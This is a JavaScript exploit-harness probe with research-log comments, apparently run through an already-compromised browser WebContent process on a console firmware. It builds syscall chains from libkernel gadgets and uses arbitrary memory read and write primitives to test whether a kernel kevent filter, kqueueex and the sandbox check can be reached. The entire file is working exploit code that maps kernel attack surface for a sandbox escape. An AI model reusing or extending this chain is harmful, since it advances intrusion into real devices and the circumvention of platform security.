// p903 -- the errno of the kevent filter -15 rejection on 14.10 WebContent (bench hex0x42424242, 2026-12-14)
//
// WHY: p902 (same day, VERDICT 89/91) measured EV_ADD of filter -15 returning -1 with the
// process alive, and could not say why. The section 16.19 table separates exactly these:
//     errno 22 (EINVAL)   the handler ran and rejected the shape (filter absent / bad args)
//     errno 1  (EPERM)    filtered by the sandbox
//     errno 78 (ENOSYS)   no handler for this process
// That difference decides whether anything is left to try on this filter.
//
// HOW ERRNO IS READ, WITHOUT A NEW GADGET:
// targets.syscall_wrapper enters the libkernel stub after its "mov rax,SYSNO", at
// "mov r10,rcx; syscall; jb <error path>; ret" (findings/state/STATE.md:2682, 2920). The
// error path returns -1 and is where errno is written for the thread. targets.errno_fn is
// the address of libkernel __error(), the function that returns the address of this
// thread's errno slot (the symbol resolve_kernel uses to derive libkernel_base, boot.js:201).
//   round 1 chain:  kevent(...)  ->  __error()
// build_call_sequence stores the rax of EVERY call (rop.js: "if (results) ... store_rax"),
// so the next round sees POC_PREV = [pid, kevent_ret, errno_ptr]. Round 2 then reads the
// 4 bytes at errno_ptr with the chain's own read_memory (the CSS reader that reads the
// GOT before the pivot). No gadget beyond those the harness already uses today.
//
// CONTROL: close(-1) must leave EBADF = 9, read the same way in the same run. If the
// control does not read 9, the errno path is not trustworthy and the result says so.
//
// THIRD READING: kqueueex(141) with the four zeros p901 called six times (ret 8 each time;
// findings/SYSENT_PRESENCE_14_10.md records 22 for the game process). The Lua loader reports
// through its own wrapper, the chain reads raw rax: if errno reads 22 here, the two numbers
// are the same call seen from two layers and there is no capability difference to chase.
//
// IDENTITY (last round): getuid() and is_in_sandbox(585). 585 is a no-argument boolean
// (root vnode compared with rootvnode; findings/VERIFIED_HANDLER_ANALYSIS.md:245) measured 1
// for the game process. It tells whether this WebContent sits in the same sandbox, which is
// the credential the EPERM group of syscalls is gated on.
//
// ROUND MECHANICS (bench-ext boot.js): round N runs [getpid, ...plan]; round N+1 sees the
// results as POC_PREV ([0] = getpid, [1] = plan[0], [2] = plan[1]). Re-assignable globals.
// The kevent add is the only risky call and is beaconed before it fires.
function kq15e_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 6;

  if (!globalThis.K15E) {
    globalThis.K15E = { KQUEUE: 0x16a, KQUEUEEX: 0x8d, KEVENT: 0x16b, CLOSE: 6, EV_ADD: 1, EV_ONESHOT: 0x10, IS_IN_SANDBOX: 0x249, kq: 0, add: 'na', e_add: 'na', e_ctl: 'na', ctl: 'na' };
    const K = globalThis.K15E;
    K.ch_add = malloc(0x40);
    for (let i = 0; i < 0x40; i += 4) write32(K.ch_add + i, 0);
    write16(K.ch_add + 8, 0xfff1);          // filter -15
    write16(K.ch_add + 10, K.EV_ADD | K.EV_ONESHOT);
  }
  const K = globalThis.K15E;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 0 : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });

  // read the int that the pointer `ptr` (a POC_PREV BigInt) points to
  const readErrnoAt = (ptr, label) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return { ptr: 'na', val: 'no_pointer' };
    try {
      const bytes = read_memory(Number(ptr), 4, label);
      const v = (bytes[0] | (bytes[1] << 8) | (bytes[2] << 16) | (bytes[3] << 24)) >>> 0;
      return { ptr: '0x' + ptr.toString(16), val: String(v) };
    } catch (e) {
      return { ptr: '0x' + ptr.toString(16), val: 'read_failed:' + String((e && e.message) || e).slice(0, 40) };
    }
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.KQUEUE, [])];
  } else if (r === 1) {
    K.kq = s64(P[1]);
    beacon('K15E_KQ', 'kqfd=' + K.kq + '|done=1');
    flush_beacons();
    if (!(K.kq > 0 && K.kq < 64)) {
      beacon('K15E_SUM', 'kqfd=' + K.kq + '|add=na|errno_add=na|ctl_close_m1=na|errno_ctl=na|ctl_ok=0|meaning=kqueue_refused|done=1');
      flush_beacons();
      K.done = true;                         // stop here: nothing below is meaningful without a kq
      plan = getpid();
    } else {
      beacon('K15E_CALL', 'op=add|kq=' + K.kq + '|filter=-15|flags=0x11|ident=0|fflags=0');
      flush_beacons();
      plan = [sc(K.KEVENT, [K.kq, K.ch_add, 1, 0, 0, 0]), call(T.errno_fn, [])];
    }
  } else if (r === 2) {
    if (K.done) {                            // kqueue was refused: only the getpid plan remains
      plan = getpid();
    } else {
    K.add = s64(P[1]);
    const a = readErrnoAt(P[2], 'ERRNO_ADD');
    K.e_add = a.val;
    beacon('K15E_ADD', 'kqfd=' + K.kq + '|add=' + K.add + '|errno_ptr=' + a.ptr + '|errno=' + a.val + '|alive=1|done=1');
    flush_beacons();
    // control: close(-1) must leave EBADF (9) where __error() points
    plan = [sc(K.CLOSE, [-1]), call(T.errno_fn, [])];
    }
  } else if (r === 3) {
    if (K.done) {
      plan = getpid();
    } else {
    const c = readErrnoAt(P[2], 'ERRNO_CTL');
    K.e_ctl = c.val;
    K.ctl = s64(P[1]);
    beacon('K15E_CTL', 'ctl_close_m1=' + K.ctl + '|errno_ptr=' + c.ptr + '|errno=' + c.val + '|ctl_ok=' + (c.val === '9' ? 1 : 0) + '|done=1');
    flush_beacons();
    // third reading: kqueueex with the same four zeros p901 called six times (ret 8 each time).
    // If errno reads 22 here, the 8 is what the stub returns on that path and the presence
    // table's 22 (the Lua loader's own wrapper) is the same call seen from another layer.
    plan = [sc(K.KQUEUEEX, [0, 0, 0, 0]), call(T.errno_fn, [])];
    }
  } else if (r === 4) {
    if (K.done) {
      plan = getpid();                       // kqueue refused: the summary already went out in round 1
    } else {
    // the errno slot is ONE per thread and every call rewrites it: the control value was read in
    // round 3 (K.e_ctl) and must not be re-read here, after kqueueex has overwritten the slot
    const c = { val: K.e_ctl };
    const x = readErrnoAt(P[2], 'ERRNO_KQX');
    const ctlOk = c.val === '9';
    const e = Number(K.e_add);
    const meaning = K.add !== -1 ? 'add_did_not_fail' : e === 22 ? 'EINVAL_handler_rejected_shape'
      : e === 1 ? 'EPERM_sandbox' : e === 78 ? 'ENOSYS_no_handler' : 'unclassified_' + K.e_add;
    beacon('K15E_SUM', 'kqfd=' + K.kq + '|add=' + K.add + '|errno_add=' + K.e_add +
      '|ctl_close_m1=' + K.ctl + '|errno_ctl=' + K.e_ctl + '|ctl_ok=' + (ctlOk ? 1 : 0) +
      '|meaning=' + (ctlOk ? meaning : 'UNTRUSTED_errno_path') +
      '|kqx=' + s64(P[1]) + '|errno_kqx=' + x.val + '|alive=1|done=1');
    flush_beacons();
    // identity of this WebContent, for the credential axis (findings/SESSION_2026-12-14.md
    // section 5): is_in_sandbox(585) is a 20-instruction boolean with no argument, measured 1
    // for the game process (findings/SYSENT_PRESENCE_14_10.md). No argument, no risk.
    plan = [sc(SYSCALL.getpid, []), sc(SYSCALL.getuid, []), sc(K.IS_IN_SANDBOX, [])];
    }
  } else if (r === 5) {
    if (K.done) {
      plan = getpid();                       // kqueue refused: no identity round was issued
    } else {
    beacon('K15E_ID', 'pid=' + s64(P[1]) + '|uid=' + s64(P[2]) + '|is_in_sandbox=' + s64(P[3]) +
      '|game_process_is_in_sandbox=1|done=1');
    flush_beacons();
    plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1'];
  return plan;
}

function kq15e_done() {
  return (globalThis.POC_ROUND || 0) >= 5;
}

var poc_run = kq15e_run;
var poc_done = kq15e_done;
